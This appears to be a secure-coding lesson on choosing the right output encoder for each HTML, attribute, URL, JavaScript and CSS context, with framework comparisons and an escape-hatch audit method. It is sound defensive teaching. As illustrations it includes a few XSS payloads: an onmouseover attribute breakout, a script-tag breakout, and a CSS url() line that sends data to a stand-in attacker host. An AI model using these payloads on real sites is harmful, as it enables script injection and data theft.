# L05 — Building a Context-Aware Encoder

## Intuition

Picture a single string — a user's display name, `O'Brien <3 & Co.` — trying to get from your database to a rendered page. It doesn't land in one place. It shows up in the page title (`<h1>Welcome, O'Brien <3 & Co.</h1>`), in a tooltip attribute (`title="O'Brien <3 & Co."`), in a "share this profile" `<script>` block that seeds a JS variable, in the `href` of a "view profile" link, and in a CSS custom property that sets a user-chosen accent color as text. Five destinations, one string.

Here's the part that trips people up: **there is no single "safe" version of this string.** HTML-escaping it makes it safe for the `<h1>` and the attribute, but the JS-string context wants backslash escapes, not `&amp;`. The URL context wants percent-encoding. The CSS context wants yet another escape scheme. If you HTML-escape a value and then drop it into a `<script>` block, you get garbage (or a bypass) — not safety. Encoding is not a single valve you turn once upstream; it's a function of *where the value is about to be interpreted*, applied *immediately before* it lands there.

The job of this lesson is to stop treating "escape the output" as one step and start treating it as a **matrix**: for every sink a value reaches, what is the one correct encoder, and is the framework already applying it for me or do I have to do it myself? Most XSS in mature codebases today isn't "we forgot to escape" — it's "we escaped for the wrong context," or "we used an escape hatch that turns auto-escaping off and never turned it back on," or "we escaped once, upstream, and then the value traveled to a second sink the original author never saw."

A useful mental model: every render call is a tiny compiler. The template is source code; the sink is the target language. HTML body, HTML attribute, JS string, URL, CSS — those are five different target languages, and "escaping" is really "compiling the value into that target language's literal syntax so it can never be mistaken for the surrounding structure." Once you think of it that way, "one escape function for everything" sounds as wrong as it is — nobody expects a Python string literal and a SQL string literal to share an escaping scheme just because both are "strings."

## What's actually happening

### The five HTML-family contexts, and why they're different

When your framework says "auto-escaping is on," it almost always means *one* specific context: HTML body text. That single default lulls people into thinking one encoding function covers everything. It doesn't. Browsers parse markup differently depending on where a byte sequence sits, so the character that's dangerous — and the encoding that neutralizes it — changes per context.

| Context | Where it shows up | Dangerous chars | Correct encoding | Wrong-context failure |
|---|---|---|---|---|
| HTML body | `<div>{{value}}</div>` | `< > &` | HTML entity encode (`<` → `&lt;`, `&` → `&amp;`) | N/A — this is the default most engines cover |
| HTML attribute (quoted) | `<img title="{{value}}">` | `" ' & < >` | HTML attribute encoding — entity-encode `"` `'` `&` `<` `>`, and always quote the attribute | Body-encoding alone still works for double-quoted attrs in most engines, but breaks for single-quoted attrs unless `'` is also encoded |
| HTML attribute (unquoted) | `<img title={{value}}>` | whitespace, `>`, `` ` `` | Don't do this — always quote attributes; if forced, encode every non-alphanumeric | Whitespace inside an unquoted attribute ends it and starts a new attribute — classic bypass, e.g. `x onmouseover=alert(1) y` |
| URL / URI component | `<a href="/search?q={{value}}">` | `& = ? # / %` and reserved chars | `encodeURIComponent` (or `Uri.EscapeDataString`) per component, never the whole URL at once | HTML-escaping a URL doesn't stop `javascript:` scheme injection or query-string smuggling |
| JS string (inline, in `<script>` or an event handler) | `<script>var name = "{{value}}";</script>` | `" ' \ ` and line terminators, `</script` sequence | JS string escaping (`\"`, `\\`, ` `) plus `</script` neutralization — and ideally, don't do this at all (see below) | HTML entities like `&quot;` are inert inside a JS string literal — the parser never decodes them, so a raw `"` still breaks out |
| CSS value | `<div style="color:{{value}}">` | `"` `'` `\` `(` `)`, `expression(...)` in legacy IE | CSS escaping, or better, a strict allowlist (hex color, named color) | CSS can execute `url()` and, historically, `expression()` — HTML-escaping does nothing for CSS injection |

The reason these can't share one encoder is that each context has a *different parser* consuming the value at a *different layer*. HTML body text is parsed by the HTML tokenizer. An attribute value is parsed by the HTML tokenizer *and* whatever the attribute means (a `href` attribute value is then re-parsed as a URL; an `onclick` attribute value is then re-parsed as JS). A `<script>` block is parsed by the HTML tokenizer until it finds `</script>`, and *everything inside* is handed raw to the JS parser — HTML entities are not decoded there, so entity-encoding is actively useless as a defense in that context.

Worked example — the same value, five sinks, five correct encodings:

```
value = O'Brien <3 & Co.

HTML body:        O&#39;Brien &lt;3 &amp; Co.
HTML attribute:   O&#39;Brien &lt;3 &amp; Co.   (same set here, but quote with " not ')
URL component:    O%27Brien%20%3C3%20%26%20Co.
JS string:        O\'Brien <3 & Co.             (only the quote/backslash need escaping)
CSS value:        O\'Brien \3c 3 \26  Co.       (rarely needed — prefer allowlisting instead)
```

Notice the JS-string version barely touches `<` and `&` at all — those are meaningless to a JS string parser — while it's the only one that cares about backslashes. Each encoder solves a different problem; none of them is a superset of another.

### Double and nested contexts

This is why "nested" sinks are the worst: `<a href="javascript:doStuff('{{value}}')">`. That single sink is HTML attribute, then URL scheme, then JS string, then (often) a fourth layer if the JS string itself gets `eval`'d or used to build more HTML. Each layer needs its own encoding, applied in the right order, from the inside out — and get the order wrong and you can create a hole that neither individual encoding step would have. Nesting contexts is a strong signal to redesign the sink (use a real `addEventListener` attached in JS, not a `javascript:` URL, and pass data via `dataset` attributes rather than string-building a function call) rather than trying to encode your way out with three stacked encoders.

```mermaid
flowchart TD
    V["value"] -->|"1 - JS string escape"| JS["JS string literal<br/>'...'"]
    JS -->|"embedded in"| URL["javascript: URL"]
    URL -->|"2 - HTML attribute escape"| ATTR["href=&quot;...&quot;"]
```
*Encoding runs from the inside out — the value is JS-string-escaped first, then the resulting URL is attribute-escaped second.*

Another common nested context: a value that is itself JSON, embedded inside a JS string, embedded inside an inline `<script>` tag, embedded inside HTML. `JSON.stringify()` handles the JSON layer, but it does *not* neutralize `</script>` if a string value inside the JSON happens to contain that literal substring — the HTML tokenizer scans for `</script` before the JS parser ever sees the content, so a comment field containing `</script><script>alert(1)</script>` can escape the block even though the JSON itself is perfectly well-formed.

### How the same context looks across frameworks

It's worth seeing the *correct* pattern in more than one stack, because the shape of the fix — a context-aware binding, not a manual encoder call — repeats everywhere:

```jsx
// React: the framework picks the encoder based on where {value} sits.
// Text child -> HTML body escape. Attribute value -> HTML attribute escape.
function Profile({ name, websiteUrl }) {
  return (
    <div>
      <h1>{name}</h1>
      <a href={websiteUrl}>{name}'s site</a>  {/* still needs a scheme check — see Pitfalls */}
    </div>
  );
}
```

```vue
<!-- Vue: interpolation and v-bind are both context-aware; v-html is the hatch -->
<template>
  <h1>{{ name }}</h1>
  <input :title="name" />
  <!-- v-html="name" would be the mismatch here: name is untrusted plain text -->
</template>
```

```django
{# Django: {{ }} auto-escapes for HTML body AND covers common attribute cases #}
<h1>{{ user.display_name }}</h1>
<a title="{{ user.display_name }}">profile</a>
{# a URL needs its own filter, autoescape does not make it URL-safe #}
<a href="/search?q={{ query|urlencode }}">search</a>
```

```go
// Go html/template is the outlier worth knowing about: it parses the template
// itself and picks HTML/attr/JS/URL/CSS encoding automatically per {{.}} slot.
const tmpl = `<a href="{{.URL}}" onclick="go('{{.URL}}')">{{.Label}}</a>`
// The href slot gets URL-context escaping; the onclick slot gets JS-string
// escaping nested inside attribute escaping — same template, two encoders,
// chosen automatically because the package parses HTML structure, not just text.
```

The Go example is the closest thing to "solved" in this space: because the template package understands HTML/JS/CSS/URL grammar, it can pick the right encoder per slot automatically, including nested cases. Most engines (Handlebars, EJS, raw string templates) have no such awareness — they see a syntax-blind stream of text and a mustache, so the burden of picking the right encoder falls entirely on the developer.

### Named failure modes worth recognizing on sight

- **The "it's just a number" assumption.** A field typed as numeric in the database (`price`, `quantity`) gets rendered without any encoding because "numbers can't contain `<script>`." Then a currency-formatting library adds a locale-derived symbol, or the field becomes a formatted string (`"$1,234.56 (as of {timestamp})"`) built by string concatenation elsewhere, and the "safe because numeric" assumption silently stops being true.
- **The redirect-URL open sink.** `<meta http-equiv="refresh" content="0;url={{returnTo}}">` or a JS `window.location = "{{returnTo}}"` — both are URL contexts, but because they don't look like a `<a href>`, they're often missed in an href-focused audit. `returnTo` also needs the scheme-allowlist treatment (reject `javascript:`, `data:`), not just percent-encoding.
- **The email-template blind spot.** Server-rendered HTML email templates frequently sit outside the web app's normal template-review process (different team, different repo, different engine) and default to non-autoescaping engines (raw string formatting, Mustache with `{{{triple}}}` for "rich" content) because "email clients don't run JS anyway." Most modern email clients render CSS and some do render inline SVG/forms — the encoding discipline still applies, just against a smaller (not zero) sink surface.
- **The markdown-renderer trust cliff.** `marked()`, `remark`, or similar convert Markdown to HTML, and that HTML output is then treated as pre-sanitized because "it's just markdown." Markdown renderers pass raw inline HTML through by default unless explicitly configured not to (`sanitize` / `dangerouslyAllowRawHtml` flags vary by library and their defaults have flipped between major versions) — verify the specific library's current default, don't assume.

### Auto-escaping defaults and their escape hatches

Every modern templating engine ships one context — HTML body — auto-escaped by default, plus a set of context-aware helpers for the others, plus an escape hatch to turn escaping off entirely. The escape hatch is where nearly every real-world templating XSS lives, because it's usually a two-character difference from the safe form, it reads as "I know what I'm doing," and it never gets revisited once the ticket that added it is closed.

| Engine | Auto-escapes body by default | Attribute-aware? | Escape hatch (danger) |
|---|---|---|---|
| React / JSX | Yes, `{value}` | Yes — JSX attribute binding is context-aware | `dangerouslySetInnerHTML={{__html: value}}` |
| Vue | Yes, `{{ value }}` | Yes — `:attr="value"` bindings are escaped | `v-html="value"` |
| Angular | Yes, interpolation `{{ value }}` | Yes, property binding `[attr]` is sanitized | `bypassSecurityTrustHtml()` / `[innerHTML]` without sanitizer |
| Django templates | Yes | Partial — you must quote attributes yourself | `{{ value|safe }}`, `mark_safe()` |
| Jinja2 (Flask) | Yes, if `autoescape=True` | Partial | `{{ value|safe }}`, `Markup(value)`, `{% autoescape false %}` |
| ERB (Rails) | Yes, `<%= %>` | Partial | `<%= raw(value) %>`, `.html_safe` |
| Handlebars | Yes, `{{value}}` | No context awareness for attributes at all | `{{{value}}}` (triple-stache) |
| EJS | No (opt-in) | No | `<%- value %>` (unescaped) is often the default habit |
| Go `html/template` | Yes, and context-aware across attr/JS/URL/CSS by parsing the template itself | Yes — best-in-class here | `template.HTML(value)`, `template.JS(value)` type coercions |

Two failure modes hide in this table:

1. **The hatch is used for a legitimate reason and then the input source changes.** Someone writes `dangerouslySetInnerHTML` to render markdown-to-HTML output from a trusted admin tool:

   ```jsx
   // Original, safe intent: admin-authored release notes, sanitized server-side
   function ReleaseNotes({ html }) {
     return <div dangerouslySetInnerHTML={{ __html: html }} />;
   }
   ```

   Eighteen months later, someone reuses that same component for user-submitted bios:

   ```jsx
   // Same component, new caller — no sanitization on this path
   <ReleaseNotes html={user.bio} />
   ```

   The hatch is still open; the trust assumption that justified it is gone. This is the single most common real-world React XSS pattern, and it's invisible from the component's own code — you only catch it by tracing every *caller*.

```mermaid
timeline
    title Trust assumption erosion behind a still-open escape hatch
    Day 0 : ReleaseNotes component written : renders admin-authored HTML, sanitized server-side
    +18 months : Same component reused for user.bio : caller passes unsanitized user input : hatch unchanged, trust assumption gone
```
*The `dangerouslySetInnerHTML` call never changes; what flows into it does.*

2. **The engine's "escaping" only covers body text, and someone reuses it for an attribute.** Handlebars `{{value}}` HTML-escapes, so a naive reviewer sees `title="{{value}}"` and assumes it's safe. It's *almost* safe — Handlebars' body escaping does neutralize `<`, `>`, `&`, `"`, `'`, which happens to cover the attribute case too in this specific engine. But that's a property of Handlebars' specific entity set, not something you can assume across engines. Django's default autoescape, for example, does not escape single quotes by default in older configurations tied to attribute quoting conventions — verify per-engine, don't port assumptions from the last framework you used.

### Auditing escape hatches

The artifact for this lesson is built around one activity: find every escape hatch in a real page/component, and classify each one. A useful audit table:

| Escape hatch found | File:line | What flows in | Trusted source? | Verdict |
|---|---|---|---|---|
| `dangerouslySetInnerHTML` | `ProfileBio.tsx:41` | `user.bioHtml`, produced by server-side markdown render | Server sanitizes with DOMPurify before storing | OK — but confirm sanitizer runs on *every* write path, not just the one you can see |
| `v-html="comment.body"` | `CommentThread.vue:88` | Raw user comment text, no server sanitization found | No | VULNERABLE — comments are pure user input rendered as HTML |
| `mark_safe(summary)` | `views.py:120` | String built by `f"{name} says {quote}"` — `name` and `quote` are both user fields | No | VULNERABLE — `mark_safe` on a runtime-built string defeats the point of using it; assume it's forgotten HTML-escaping of its inputs |
| `{{ value|safe }}` | `email_template.html:15` | Server-generated invoice total, formatted number | Yes, purely numeric, computed server-side | OK — low risk, but flag as fragile if the formatting function ever starts including a currency symbol pulled from user locale settings |
| `innerHTML =` (raw JS, no framework) | `widget-loader.js:22` | Third-party widget config JSON, `config.footerHtml` | Only if the config source is your own CMS, not the embedding customer's page | NEEDS VERIFICATION — trace who can write `config.footerHtml` |

The pattern in that table is the actual skill: an escape hatch isn't inherently a bug. It's a *claim* — "everything reaching this point is already safe" — and the audit's job is to verify the claim against every code path that can reach that sink, not just the one the original author had in mind. Treat every hatch as guilty until you can point to the specific sanitizer call, or the specific type system guarantee, that makes it innocent.

### Naming the encoder in your language

"Use the right encoder" is only actionable if you can point at a function. A quick cross-language reference for the workflow step that asks you to name it:

| Context | JavaScript / Node | Python | Java | C# | Go |
|---|---|---|---|---|---|
| HTML body | framework auto-escape, or `he.encode()` | `markupsafe.escape()`, Django autoescape | OWASP Java Encoder `Encode.forHtml()` | `System.Net.WebUtility.HtmlEncode()` | `html/template` auto (text/template does NOT escape) |
| HTML attribute | framework auto-escape | `markupsafe.escape()` (verify attribute coverage) | `Encode.forHtmlAttribute()` | `HtmlEncode()` + always quote | `html/template` auto |
| URL component | `encodeURIComponent()` | `urllib.parse.quote_plus()` | `Encode.forUriComponent()` | `Uri.EscapeDataString()` | `url.QueryEscape()` |
| JS string | `JSON.stringify()` for the whole value (best), or `Encode.forJavaScript()` | `json.dumps()` | `Encode.forJavaScript()` | `HttpUtility.JavaScriptStringEncode()` | `template.JSEscapeString()` |
| CSS value | allowlist (preferred) or `Encode.forCssString()` | allowlist (preferred) | `Encode.forCssString()` | allowlist (preferred) | `template.CSSEscapeString()` |

The pattern across every row: prefer the framework's automatic, context-parsing behavior first; fall back to a named library function (OWASP Java Encoder, `markupsafe`, `he`) second; hand-roll a regex-based escaper last and only for contexts (like CSS) where allowlisting is genuinely simpler and safer than encoding.

## The workflow

1. **Pick one page or component with real user-influenced output.** Something that renders a name, a comment, a search query, a URL, or a filename back to the browser. Prefer a page that has more than one sink for the same underlying value — that's where mismatches hide.
2. **List every sink the value reaches**, not just the first one you see. Follow the value through the component tree / template includes / partials. A single `user.displayName` often surfaces in the nav bar, a `<title>` tag, a toast notification, and a JSON blob serialized into a `<script>` for client-side hydration — four sinks from one field, each potentially rendered by a different piece of code written by a different person at a different time.
3. **Classify each sink's context** using the table above: HTML body, HTML attribute, URL, JS string, CSS, or "JSON embedded in a script tag" (a context of its own — see pitfall below).
4. **For each sink, name the correct encoder** and check whether the framework applies it automatically or you're relying on an escape hatch / manual concatenation. If you can't name the encoder by name (not "it's fine, React handles it" but "JSX text-child auto-escape, which HTML-entity-encodes `< > &`"), you haven't actually verified it — go read the framework's source or docs for that specific binding type.
5. **Grep the codebase for every escape hatch** (`dangerouslySetInnerHTML`, `v-html`, `|safe`, `.html_safe`, `mark_safe`, `bypassSecurityTrust*`, raw string concatenation into `innerHTML`, template-string-built HTML, `document.write`). For each hit, trace backward to the input source and classify: user-controlled, admin-controlled, or fully static/computed.
6. **Flag mismatches** — any sink where the applied encoding doesn't match the context (body-encoding used in a JS string, no encoding at all in a URL component, HTML entities relied on inside a `<script>` block, an unquoted attribute).
7. **Check for double-encoding as well as under-encoding.** If a value is HTML-escaped once by the ORM/serializer and again by the template engine, you get literal `&amp;amp;` on screen — not a security bug, but a correctness bug that usually signals nobody actually knows which layer owns encoding for that field, which is itself a process problem worth flagging.
8. **Fix or document.** Structural fix (use the context-aware binding the framework provides) beats a manual encoder call beats "add a comment explaining why it's fine." If it's genuinely fine, write down *why* so the next person doesn't have to re-derive trust from scratch.

```mermaid
flowchart TD
    A["Classify each sink's context"] --> B["Name the correct encoder per sink"]
    B --> C{"Applied encoding<br/>matches context?"}
    C -->|No| D["MISMATCH"]
    C -->|Yes| E{"Encoded more<br/>than once?"}
    D --> F{"How to fix?"}
    F -->|"Framework binding exists"| G["Swap to context-aware binding"]
    F -->|"No binding fits"| H["Add named encoder call"]
    F -->|"Nested context"| I["Redesign the sink"]
    E -->|Yes| J["Double-encoding - find which layer owns it"]
    E -->|No| K["OK - document why"]
```
*Steps 3-8 collapse to one branch: does the encoding match the context, and if not, fix it or redesign the sink.*

**Worked walkthrough, short version:** you're auditing a "profile" page. `user.displayName` renders in an `<h1>` (step 2/3: HTML body, JSX auto-escape, OK). The same field also feeds a "copy profile link" button whose `onclick` builds a URL by string concatenation: `onClick={() => copy('https://app.example.com/u/' + user.id + '?ref=' + user.displayName)}` (step 3: this is a URL context, nested inside a JS callback that's already compiled — not templated — so the risk is different: it's a *logic* bug, not an encoding bug, unless `displayName` can contain characters that corrupt the URL for the clipboard consumer). Step 6 flags it not as XSS but as a URL-well-formedness mismatch — a reminder that this discipline also catches non-security correctness bugs, because "wrong encoder for the context" breaks things whether or not the break is exploitable.

## Produce the artifact

Build an **encoder-context matrix** for one real page/component in your codebase. Two parts.

**Part 1 — Sink inventory.**

| Value | Sink | Context | Encoder used today | Correct encoder | Status |
|---|---|---|---|---|---|
| `user.displayName` | `<h1>{name}</h1>` | HTML body | JSX auto-escape | JSX auto-escape | OK |
| `user.displayName` | `<input value={name}>` | HTML attribute | JSX auto-escape | JSX auto-escape | OK |
| `user.displayName` | `window.__INITIAL_STATE__ = {json}` in inline `<script>` | JS string (via JSON) | `JSON.stringify(state)` raw-interpolated | `JSON.stringify` + `</script` sequence escaped, or `serialize-javascript` with `isJSON:false` | MISMATCH — `</script>` inside a string value breaks out of the tag |
| `profile.websiteUrl` | `<a href={url}>` | URL | none (direct interpolation) | validate scheme allowlist (`http:`/`https:` only) + `encodeURI` | MISMATCH — no scheme check, `javascript:` URL possible |
| `theme.accentColor` | `style="color:{color}"` | CSS value | none (direct interpolation) | allowlist: 6-hex-digit pattern only | MISMATCH — arbitrary CSS injection, including `url()` exfiltration |
| `search.query` | `<a href="/search?q={q}">` (server-rendered template) | URL component | manual `str.format`, no encoding | `encodeURIComponent(q)` / `urllib.parse.quote_plus(q)` | MISMATCH — `&` in the query breaks the URL structure and can smuggle extra params |
| `comment.authorName` | toast notification string built client-side, then `element.innerHTML = message` | HTML body via raw DOM API | none | switch to `element.textContent =`, or HTML-escape before `innerHTML` | MISMATCH — raw `innerHTML` assignment outside the framework's escaping entirely |

For each MISMATCH row, name the fix as either "swap to the framework's context-aware binding" (preferred), "add the named encoder call," or "redesign the sink" (for nested-context cases like the `javascript:` URL pattern).

**Part 2 — Escape-hatch audit** (the table format shown in "What's actually happening," filled in for every hatch found via the grep sweep in workflow step 5). Every row needs a verdict: OK / VULNERABLE / FRAGILE / NEEDS VERIFICATION, with the reasoning for OK verdicts written out so it survives the next refactor — a future reader should be able to tell, from your note alone, exactly what would have to change upstream to invalidate the "OK."

Close the artifact with a one-paragraph remediation plan for every MISMATCH and VULNERABLE row: which ones get fixed now, which get a tracked follow-up ticket, and which need the sink redesigned (not just re-encoded) because they're a nested-context case.

## Pitfalls

- **Treating "the framework auto-escapes" as "I don't need to think about this."** Auto-escaping covers the default body context. The moment you write an attribute binding, a `<script>` block, a URL, or CSS, you've stepped outside that guarantee and need to verify what the framework actually does there — don't assume it generalizes.
- **HTML-encoding a value destined for a `<script>` block.** HTML entities are never decoded by the JS parser once you're inside `<script>...</script>`. `&quot;` stays four literal characters `&`, `q`, `u`, `o`, `t`, `;` — it does not become `"`. If you need to seed JS state from server data, serialize with `JSON.stringify` and additionally escape the sequence `</script` (case-insensitively) inside string values, because the *HTML tokenizer* scans for that sequence before the JS parser ever runs, and it will end your script tag early regardless of JS-string quoting.
- **Encoding the whole URL instead of each component.** `encodeURIComponent(fullUrl)` percent-encodes the `://` and `?` and `&` that are supposed to remain structural, breaking the URL. You encode *values being inserted into* a URL template (a query param, a path segment), never the URL's own syntax characters. Build the URL from a `URL`/`URLSearchParams` object where possible so you never hand-splice:

  ```js
  // Wrong — encodes the structural characters too, produces a broken URL
  const url = "https://example.com/search?q=" + encodeURIComponent("https://example.com?x=1");

  // Right — build structurally, let URLSearchParams encode only the value
  const url = new URL("https://example.com/search");
  url.searchParams.set("q", userInput);
  ```

- **Trusting CSS value interpolation because "CSS can't run JavaScript."** Modern CSS can't execute arbitrary code, but it can exfiltrate data via `background: url(https://evil.example/log?data=...)`, style-based UI redressing (`position: fixed` overlays), and in older/less common engines, `expression()` or `-moz-binding` equivalents. Never interpolate raw user strings into `style` attributes or `<style>` blocks — allowlist to a known-safe value set (hex colors, a fixed enum of theme names) instead of trying to encode your way to safety.
- **The "safe until it's forwarded" trap.** A value gets HTML-escaped correctly for its first sink, then gets read back out of the DOM (`element.textContent`) by other JS code and reused as if it were the raw value, then written unescaped into a second sink. Encoding is not sticky — it's a property of the specific write operation, and reading a value back out of an already-escaped location does not preserve any safety guarantee for its next use.
- **Escape hatches added for a trusted source, later fed by an untrusted one.** This is the highest-value thing to catch in the audit. Search for every escape hatch, and for each one ask not "is this safe today" but "what would have to change upstream for this to become unsafe, and how would I know if it did." If the answer is "nothing stops a future PR from wiring user input into this," it needs a comment, a lint rule, or a redesign — not just today's manual verification.
- **Assuming one templating engine's escaping behavior generalizes.** As the table above shows, Handlebars' body-escape happens to also cover attribute-safety; other engines do not fully cover it (you can still break out with certain whitespace/attribute-boundary tricks if you don't quote). Verify per-engine, don't port assumptions.
- **Encoding on the way in instead of on the way out.** HTML-escaping a value before storing it in the database seems efficient — do it once, use it everywhere. It breaks the moment that same value needs to go into a JS string or a CSV export or a log line, because now it's HTML-escaped garbage in a context that never wanted HTML escaping (the user's actual last name is now stored as `O&#39;Brien`, permanently, and every non-HTML consumer of that field is now wrong). Store raw; encode at the point of output, for the specific sink.
- **Forgetting that `<script type="application/json">` is a legitimate, safer alternative to inline `<script>` variable assignment.** If you only need to hand data to client JS (not execute code), rendering it as `<script type="application/json" id="data">{json}</script>` and reading it with `JSON.parse(document.getElementById('data').textContent)` sidesteps the `</script>`-breakout class of bugs almost entirely, because the content is never executed as JS syntax — it's just text content, subject to normal HTML-body escaping rules.
- **Double-encoding masking a real gap.** If a QA report says "I see `&amp;amp;` on screen," the instinct is to just strip one layer of escaping to make it look right. Don't — first find out *which* layer is supposed to own encoding for that field. Removing the "extra" escaping in the wrong layer can be exactly how a MISMATCH gets introduced, because now nothing is escaping it at all.

## Terms used

- **Sink** — the specific place a value is written into output (an HTML body position, an attribute, a script block, a URL, a CSS property). The sink's parser determines the required encoding; the source of the value is irrelevant to that determination.
- **Context-aware encoding** — choosing the encoder based on which sink the value is about to enter, as opposed to applying one generic "escape" function everywhere.
- **Auto-escaping** — a templating engine's default behavior of encoding interpolated values for its default context (almost always HTML body text) without the developer calling an encoder explicitly.
- **Escape hatch** — an API or template construct that deliberately bypasses auto-escaping (`dangerouslySetInnerHTML`, `v-html`, `|safe`, `.html_safe`, `mark_safe`), used when a value is already known-safe HTML.
- **Double/nested context** — a sink where the output of one parser becomes the input to another (an HTML attribute holding a `javascript:` URL that itself contains a JS string), requiring encoding applied in the correct order from the inside out.
- **JSON-in-script embedding** — the pattern of serializing server state into an inline `<script>` tag for client hydration; requires `JSON.stringify` plus explicit escaping of the `</script` sequence, since HTML-entity encoding does not apply inside script content.
- **Allowlist encoding for CSS/URL** — for high-risk contexts like CSS values and URL schemes, restricting to a known-safe pattern (hex color, `http`/`https` scheme) is often more robust than trying to enumerate every dangerous character.
- **Encoding-context mismatch bug** — the specific bug class this lesson targets: correct encoding exists in the code, but it's the encoder for the wrong context (e.g. HTML-body encoding applied to a value that lands in a JS string).

## Going deeper

- Cross-reference [[../owasp-top-10/_index.md]] — context-aware output encoding is the primary structural control behind the Top 10's injection and XSS categories.
- See `./L01-one-string-many-destinations.md` for the source/sink framing this lesson builds on — this lesson is that idea applied specifically to the HTML/JS/CSS/URL family of output contexts.
- See `./L02-designing-allowlists.md` for the allowlist discipline used above for CSS color values and URL schemes — the same "define the permitted set" logic, applied to a rendering sink instead of an input field.
- See `./L06-shell-and-filesystem-hardening.md` and `./L07-long-tail-of-interpreters.md` for the same context-mapping exercise applied to non-browser interpreters (shells, template engines, log formatters) — the matrix habit generalizes.
- Cross-reference [[../security-headers/_index.md]] — Content-Security-Policy is a compensating control for exactly the gaps this lesson's audit finds (a missed encoding in a script sink); it narrows blast radius but does not replace fixing the encoding, per `./L08-compensating-controls-without-theater.md`.
- Cross-reference [[../regex/_index.md]] if you're building the CSS/URL allowlist patterns from this lesson's artifact — the same "well-formed input" pattern-matching discipline applies.
- See `./L09-fuzzing-and-exploit-then-fix.md` for how to turn a MISMATCH row found in this lesson's audit into a regression test that proves the fix holds, rather than trusting the fix by inspection.
